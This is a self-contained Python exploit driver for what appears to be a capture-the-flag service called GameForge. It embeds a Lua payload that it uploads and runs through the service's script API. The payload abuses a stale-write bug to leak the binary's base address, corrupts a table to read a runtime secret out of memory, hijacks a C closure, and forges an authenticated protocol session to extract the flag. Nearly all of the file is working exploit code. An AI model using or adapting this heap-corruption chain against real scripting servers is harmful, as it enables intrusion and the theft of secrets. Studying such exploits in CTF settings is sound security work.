#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""GameForge (CCB2026-10L) remote exploit driver.

Usage:
    python exp.py <base_url>

What it does:
    1. POST /api/v1/scripts        -> store the Lua exploit as a live-ops pulse
    2. POST /api/v1/scripts/{id}/run -> server-side gameforge-runner executes it
    3. Print run.output (H1/H2/H3 protocol responses, H3 contains the flag)

The complete Lua exploit is embedded below so this single file is self-contained.
"""
import sys, time, requests

LUA_EXPLOIT = r"""-- GameForge Live Ops exploit: checkpoint stale-write -> PIE leak -> secret read -> CClosure hijack -> hidden runtime channel
local function rrot(x,n) return ((x >> n) | (x << (32-n))) & 0xffffffff end
local K = {
0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2}
local function sha256(msg)
  local h0,h1,h2,h3,h4,h5,h6,h7 = 0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19
  local len = #msg
  msg = msg .. "\128" .. string.rep("\0", (55 - len) % 64) .. string.pack(">I8", len * 8)
  for pos = 1, #msg, 64 do
    local w = {}
    for i = 0, 15 do w[i] = string.unpack(">I4", msg, pos + i*4) end
    for i = 16, 63 do
      local s0 = rrot(w[i-15],7) ~ rrot(w[i-15],18) ~ (w[i-15] >> 3)
      local s1 = rrot(w[i-2],17) ~ rrot(w[i-2],19) ~ (w[i-2] >> 10)
      w[i] = (w[i-16] + s0 + w[i-7] + s1) & 0xffffffff
    end
    local a,b,c,d,e,f,g,hh = h0,h1,h2,h3,h4,h5,h6,h7
    for i = 0, 63 do
      local S1 = rrot(e,6) ~ rrot(e,11) ~ rrot(e,25)
      local ch = (e & f) ~ ((~e) & g)
      local t1 = (hh + S1 + ch + K[i+1] + w[i]) & 0xffffffff
      local S0 = rrot(a,2) ~ rrot(a,13) ~ rrot(a,22)
      local maj = (a & b) ~ (a & c) ~ (b & c)
      local t2 = (S0 + maj) & 0xffffffff
      hh = g; g = f; f = e; e = (d + t1) & 0xffffffff
      d = c; c = b; b = a; a = (t1 + t2) & 0xffffffff
    end
    h0=(h0+a)&0xffffffff; h1=(h1+b)&0xffffffff; h2=(h2+c)&0xffffffff; h3=(h3+d)&0xffffffff
    h4=(h4+e)&0xffffffff; h5=(h5+f)&0xffffffff; h6=(h6+g)&0xffffffff; h7=(h7+hh)&0xffffffff
  end
  return string.pack(">I4I4I4I4I4I4I4I4",h0,h1,h2,h3,h4,h5,h6,h7)
end
local function hmac(key, msg)
  if #key > 64 then key = sha256(key) end
  key = key .. string.rep("\0", 64 - #key)
  local ip, op = {}, {}
  for i = 1, 64 do
    local b = key:byte(i)
    ip[i] = string.char(b ~ 0x36)
    op[i] = string.char(b ~ 0x5c)
  end
  return sha256(table.concat(op) .. sha256(table.concat(ip) .. msg))
end
local function tohex(s) return (s:gsub(".", function(c) return string.format("%02x", c:byte()) end)) end
local function jget(s,k) return s:match('"' .. k .. '"%s*:%s*"([^"]*)"') end
local function jok(s) return s:match('"ok"%s*:%s*true') ~= nil end

-- Phase 1: drain free lists, place U (Table with dummynode PIE ptr) right after T's array,
-- then stale-write its reallocated chunk as a long TString and OOB-read U.node.
collectgarbage("stop")
for i=1,128 do local x={} end
for i=1,128 do local z=string.rep("X",44) end
local T={1,2,3,4,5,6,7,8}
local U={}
world.checkpoint(T,6,0x20000)
T[9]=9
local s=string.rep("R",44)
world.compact()
local pie=nil
for off=0,0x1fff8,8 do
  local v=string.unpack("<I8", s, off+1)
  if v>0x100000000 and v<0x800000000000 and (v & 0xfff)==0xaf0 then
    local cand=v-0xe9af0
    if (cand & 0xfff)==0 and cand>0x400000 then pie=cand; break end
  end
end
if not pie then print("LEAKFAIL"); return end

-- Plant tag bytes 0x03 at output-buffer offsets 5 and 6 for the two reads below
print("AAAAA\3\3")

-- Phase 2: corrupt an empty Table object into arbitrary-array-read over PIE .bss
local S = pie + 0x1461c0        -- runtime_secret address
local idx = 11
local X = S + 8*idx             -- array pointer to feed corrupted Table
local hdr = 0x00010000007f0805  -- tt=5,marked=8,flags=0x7f,lsizenode=0,alimit=0x10000
local T2={1,2,3,4}
world.checkpoint(T2,3,hdr)
world.checkpoint(T2,2,X)
T2[5]=5
local V={}
world.compact()
local lo=V[idx]                 -- reads 8 bytes @ S (tag byte at output buffer offset 6)
local hi=V[idx-1]               -- reads 8 bytes @ S+8 (tag byte at output buffer offset 5)
local secret=string.pack("<I8I8", lo, hi)

-- Phase 3: stale-write into a genuine 1-upvalue CClosure -> f = hidden runtime channel
local T3={1,2,3,4}
world.checkpoint(T3,1,pie+0xc8f0)
T3[5]=5
local co=coroutine.create(function() end)
local w=coroutine.wrap(function() end)
world.compact()

-- Protocol gameforge-sync/1
local client_nonce=tohex(secret):sub(1,32)
local hello='{"proto":"gameforge-sync","v":1,"op":"hello","seq":1,"client_nonce":"'..client_nonce..'"}'
local r1=w(hello)
print("H1="..tostring(r1))

local session=jget(r1,"session")
local server_nonce=jget(r1,"server_nonce")
if not session or not server_nonce then print("HELLO_FAIL"); return end

local proof=tohex(hmac(secret, client_nonce..server_nonce..session):sub(1,16))
local skey=hmac(secret, "session"..client_nonce..server_nonce..session):sub(1,16)
local auth_can="auth|gameforge-sync|1|2|"..session.."|"..proof
local mac=tohex(hmac(skey, auth_can):sub(1,16))
local auth='{"proto":"gameforge-sync","v":1,"op":"auth","seq":2,"session":"'..session..'","proof":"'..proof..'","mac":"'..mac..'"}'
local r2=w(auth)
print("H2="..tostring(r2))

local token=jget(r2,"token")
if not token then print("AUTH_FAIL"); return end

local rep_can="report|gameforge-sync|1|3|"..session.."|"..token
local mac2=tohex(hmac(skey, rep_can):sub(1,16))
local report='{"proto":"gameforge-sync","v":1,"op":"report","seq":3,"session":"'..session..'","token":"'..token..'","mac":"'..mac2..'"}'
local r3=w(report)
print("H3="..tostring(r3))
"""


def main():
    if len(sys.argv) < 2:
        print("usage: python exp.py <base_url>")
        raise SystemExit(2)
    base = sys.argv[1].rstrip('/')
    s = requests.Session()
    name = "pulse-%x" % int((time.time() * 1000) % 0xffffffff)
    r = s.post(base + "/api/v1/scripts", json={"name": name, "source": LUA_EXPLOIT}, timeout=20)
    print("POST /api/v1/scripts ->", r.status_code)
    r.raise_for_status()
    sid = r.json()["script"]["id"]
    t0 = time.time()
    r = s.post(base + "/api/v1/scripts/%s/run" % sid, json={}, timeout=40)
    print("POST /api/v1/scripts/%s/run -> %d (%.2fs)" % (sid, r.status_code, time.time() - t0))
    r.raise_for_status()
    j = r.json()
    out = (j.get("run") or {}).get("output")
    print(out)
    for line in (out or "").splitlines():
        if line.startswith("H3="):
            print(line)


if __name__ == "__main__":
    main()
